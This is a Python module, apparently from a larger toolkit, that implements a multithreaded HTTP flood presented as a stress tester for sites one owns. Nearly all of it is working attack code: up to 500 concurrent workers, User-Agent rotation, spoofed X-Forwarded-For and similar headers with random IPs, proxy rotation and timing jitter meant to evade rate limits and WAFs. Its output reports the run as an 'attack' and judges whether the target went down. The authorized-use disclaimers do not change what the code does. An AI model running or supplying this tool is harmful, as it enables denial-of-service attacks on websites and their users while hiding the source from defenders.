"""Professional HTTP stress / DoS tester for targets you OWN.

Built to test a website before you sell it: push real traffic and see whether
the site (and its rate limiting / WAF) survives. Includes the standard
rate-limit-bypass techniques that attackers use, so you can verify your
defences actually hold:

  * User-Agent rotation          (attacker varies UA to dodge UA rules)
  * IP-spoofing headers          (X-Forwarded-For / X-Real-IP / CF-Connecting-IP)
  * Proxy rotation               (send traffic from many source IPs)
  * Request jitter               (randomized delays to evade burst detectors)
  * Multiple HTTP methods/body   (not just GET)

The tool ALWAYS prints a stop time (auto or user-initiated) and a final
WEBSITE VERDICT so you know whether your site survived or went down.

AUTHORIZED USE ONLY: point this only at websites you own or have written
permission to stress-test. Unauthorized DoS attacks are illegal.
"""
import random
import statistics
import threading
import time
from datetime import datetime
from urllib.parse import urlparse

import httpx

from .base import safe_int

DEFAULT_UA = "HomandStress/2.0 (authorized load test)"
UA_POOL = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:127.0) Gecko/20100101 Firefox/127.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:126.0) Gecko/20100101 Firefox/126.0",
    "curl/8.7.1",
    "Go-http-client/2.0",
    "python-requests/2.32.0",
]
SPOOF_HEADERS = ["X-Forwarded-For", "X-Real-IP", "CF-Connecting-IP",
                 "True-Client-IP", "X-Client-IP", "X-Originating-IP"]

MAX_CONCURRENCY = 500
MAX_REQUESTS = 100000
MAX_DURATION = 3600
MAX_JITTER_MS = 5000


def available():
    return True


def _norm_url(raw):
    raw = (raw or "").strip()
    if not re_match_http(raw):
        raw = "https://" + raw
    try:
        p = urlparse(raw)
        if p.scheme not in ("http", "https") or not p.hostname:
            return ""
    except Exception:  # noqa
        return ""
    return raw.rstrip("/")


def re_match_http(raw):
    return raw.lower().startswith("http://") or raw.lower().startswith("https://")


def _rand_ip():
    return ".".join(str(random.randint(1, 255)) for _ in range(4))


def _now_str():
    return datetime.now().strftime("%H:%M:%S")


def _parse_proxies(raw):
    if not raw:
        return []
    out = []
    for chunk in raw.replace(",", "\n").splitlines():
        p = chunk.strip()
        if p:
            out.append(p)
    return out


def run(jid, job, tasks, params):
    url = _norm_url(params.get("url", ""))
    if not url:
        tasks.log(jid, "[!] Invalid URL.\n")
        return
    method = str(params.get("method") or "GET").upper()[:7]
    post_data = str(params.get("post_data") or "")
    total = safe_int(params.get("requests"), 500, 1, MAX_REQUESTS)
    duration = safe_int(params.get("duration"), 0, 0, MAX_DURATION)
    conc = safe_int(params.get("concurrency"), 25, 1, MAX_CONCURRENCY)
    timeout = safe_int(params.get("timeout"), 15, 1, 120)
    ua_mode = str(params.get("ua_mode") or "default")
    ua_custom = str(params.get("ua_custom") or "").strip()
    spoof = bool(params.get("spoof_ip"))
    proxies = _parse_proxies(str(params.get("proxy_list") or ""))
    jitter_ms = safe_int(params.get("jitter"), 0, 0, MAX_JITTER_MS)

    tasks.log(jid, f"\n[*] HTTP STRESS TEST: {url}\n")
    tasks.log(jid, "[*] AUTHORIZED USE ONLY - only attack sites you own or have "
                   "written permission to test.\n")
    tasks.log(jid, f"[*] Plan: method {method}"
                   f"{' (' + post_data[:40] + '...)' if post_data else ''} | "
                   f"{total} request(s)"
                   f"{' OR ' + str(duration) + 's' if duration else ''} | "
                   f"concurrency {conc} | timeout {timeout}s\n")

    # ------- rate-limit bypass modes -------
    modes = []
    if ua_mode == "rotate":
        modes.append("User-Agent rotation")
    if ua_custom:
        modes.append(f"custom User-Agent")
    if spoof:
        modes.append("IP-spoofing headers (X-Forwarded-For etc.)")
    if proxies:
        modes.append(f"proxy rotation ({len(proxies)} proxies)")
    if jitter_ms:
        modes.append(f"jitter 0-{jitter_ms}ms")
    if modes:
        tasks.log(jid, "[*] RATE-LIMIT BYPASS modes active: " + ", ".join(modes) + "\n")
    else:
        tasks.log(jid, "[*] No bypass modes active (plain load test).\n")

    done, responses, http_ok, blocked, errors = 0, 0, 0, 0, 0
    codes = {}
    latencies = []
    first_error_at = [None]
    last_ok_at = [0.0]
    lock = threading.Lock()
    started = time.time()
    stop = threading.Event()

    def worker(idx):
        nonlocal done, responses, http_ok, blocked, errors
        proxy = proxies[idx % len(proxies)] if proxies else None
        headers = {}
        if ua_mode == "rotate":
            headers["User-Agent"] = random.choice(UA_POOL)
        elif ua_custom:
            headers["User-Agent"] = ua_custom
        else:
            headers["User-Agent"] = DEFAULT_UA
        headers["Accept"] = "*/*"
        try:
            client = httpx.Client(headers=headers, timeout=timeout, verify=False,
                                  follow_redirects=False, trust_env=False,
                                  proxy=proxy or None)
        except Exception as e:  # noqa
            with lock:
                tasks.log(jid, f"  worker#{idx} proxy error: {e}\n")
            return
        try:
            while not stop.is_set():
                if job.get("cancel"):
                    stop.set()
                    return
                with lock:
                    if done >= total:
                        return
                    done += 1
                    my = done
                if duration and (time.time() - started) >= duration:
                    stop.set()
                    return
                if jitter_ms:
                    time.sleep(random.random() * jitter_ms / 1000.0)
                # per-request headers
                hdrs = dict(headers)
                if spoof:
                    for name in SPOOF_HEADERS:
                        hdrs[name] = _rand_ip()
                body = None
                if method in ("POST", "PUT", "PATCH"):
                    body = post_data.encode() if post_data else None
                t0 = time.perf_counter()
                try:
                    r = client.request(method, url, headers=hdrs, content=body)
                    dt = time.perf_counter() - t0
                    with lock:
                        responses += 1
                        if r.status_code < 400:
                            http_ok += 1
                        if r.status_code in (429, 403, 503):
                            blocked += 1
                        codes[r.status_code] = codes.get(r.status_code, 0) + 1
                        latencies.append(dt)
                        last_ok_at[0] = time.time()
                        if my == 1 or my % 200 == 0:
                            tasks.log(jid, f"  req#{my} {r.status_code} {dt * 1000:.0f}ms\n")
                except Exception as e:  # noqa
                    dt = time.perf_counter() - t0
                    with lock:
                        errors += 1
                        latencies.append(dt)
                        if first_error_at[0] is None:
                            first_error_at[0] = time.time() - started
                        tasks.log(jid, f"  req#{my} ERROR: {str(e)[:100]}\n")
                if my % 25 == 0 or my >= total:
                    tasks.emit(jid, {"type": "progress", "value": my, "total": total})
        finally:
            try:
                client.close()
            except Exception:  # noqa
                pass

    threads = [threading.Thread(target=worker, args=(i,), daemon=True) for i in range(conc)]
    for t in threads:
        t.start()
    for t in threads:
        t.join()

    ended = time.time()
    elapsed = max(ended - started, 0.001)
    stopped_by_user = bool(job.get("cancel"))

    # ------- stop report -------
    attempted = done
    reach = responses / attempted if attempted else 0.0
    err_rate = errors / attempted if attempted else 0.0
    blocked_rate = blocked / responses if responses else 0.0

    tasks.log(jid, "\n" + "=" * 62 + "\n")
    if stopped_by_user:
        tasks.log(jid, f"[!] ATTACK STOPPED BY YOU at {_now_str()} "
                       f"(after {elapsed:.1f}s, {attempted:,} requests sent)\n")
    elif duration and elapsed >= duration - 0.5:
        tasks.log(jid, f"[*] Attack ended automatically at {_now_str()} after "
                       f"{elapsed:.1f}s (duration limit reached)\n")
    else:
        tasks.log(jid, f"[*] Attack completed at {_now_str()} "
                       f"({attempted:,}/{total} requests, {elapsed:.1f}s)\n")

    # ------- stats -------
    rps = responses / elapsed
    lines = [
        "=" * 62,
        f"ATTACK SUMMARY — {url}",
        "=" * 62,
        f"Requests sent:      {attempted:,}",
        f"Responses:          {responses:,}  ({reach * 100:.1f}%)",
        f"HTTP <400 (ok):     {http_ok:,}",
        f"Blocked/limited:    {blocked:,}  (429/403/503)",
        f"Errors/timeouts:    {errors:,}  ({err_rate * 100:.1f}%)",
        f"Elapsed:            {elapsed:.1f}s",
        f"Throughput:         {rps:.1f} req/s",
    ]
    if latencies:
        latencies.sort()
        p50 = statistics.median(latencies) * 1000
        p95 = latencies[min(int(len(latencies) * 0.95), len(latencies) - 1)] * 1000
        lines.append(f"Latency:            p50={p50:.0f}ms p95={p95:.0f}ms "
                     f"max={latencies[-1] * 1000:.0f}ms")
    if codes:
        lines.append("Status codes:       " + ", ".join(
            f"{c}: {n}" for c, n in sorted(codes.items())))
    if first_error_at[0] is not None:
        lines.append(f"First failure:      at {first_error_at[0]:.1f}s into the attack")
        if last_ok_at[0] > started + first_error_at[0]:
            lines.append("Recovery:           YES (site started answering again)")
        else:
            lines.append("Recovery:           NO (site stayed down after first failure)")
    tasks.log(jid, "\n".join(lines) + "\n")

    # ------- verdict -------
    tasks.log(jid, "=" * 62 + "\n")
    tasks.log(jid, "WEBSITE VERDICT\n" + "=" * 62 + "\n")
    if attempted == 0:
        verdict = "INCONCLUSIVE"
        reason = "No requests could be made at all (bad URL/proxy/target unreachable)."
    elif err_rate >= 0.8:
        verdict = "DOWN"
        reason = (f"Your site was unreachable {err_rate * 100:.0f}% of the time under attack - "
                  "it could NOT handle this load.")
    elif err_rate >= 0.35:
        verdict = "POOR"
        reason = (f"Many failures ({err_rate * 100:.0f}% errors). The site dropped connections "
                  "under load - it is not ready to sell.")
    elif blocked_rate >= 0.5:
        verdict = "GOOD (rate limiting HELD)"
        reason = (f"{blocked_rate * 100:.0f}% of your traffic was blocked/limited (429/403/503). "
                  "Your rate limiter detected the attack and is doing its job.")
    elif reach >= 0.95 and latencies and (statistics.median(latencies) * 1000) <= 3000:
        verdict = "GOOD"
        reason = ("The site answered almost everything (reach " + f"{reach * 100:.1f}%)"
                  " with healthy latency - it survived this attack.")
    elif reach >= 0.6:
        verdict = "POOR"
        reason = (f"The site responded ({reach * 100:.0f}%) but degraded under load "
                  "(high latency / partial failures).")
    else:
        verdict = "POOR"
        reason = "The site could not keep up with the requests sent."
    tasks.log(jid, f"VERDICT: {verdict}\n")
    tasks.log(jid, f"WHY: {reason}\n")
    tasks.log(jid, "=" * 62 + "\n")
    tasks.log(jid, "[!] Authorized use only. If this is not your site, stop immediately.\n")
    tasks.step(jid, f"Stress test finished. Verdict: {verdict}.")
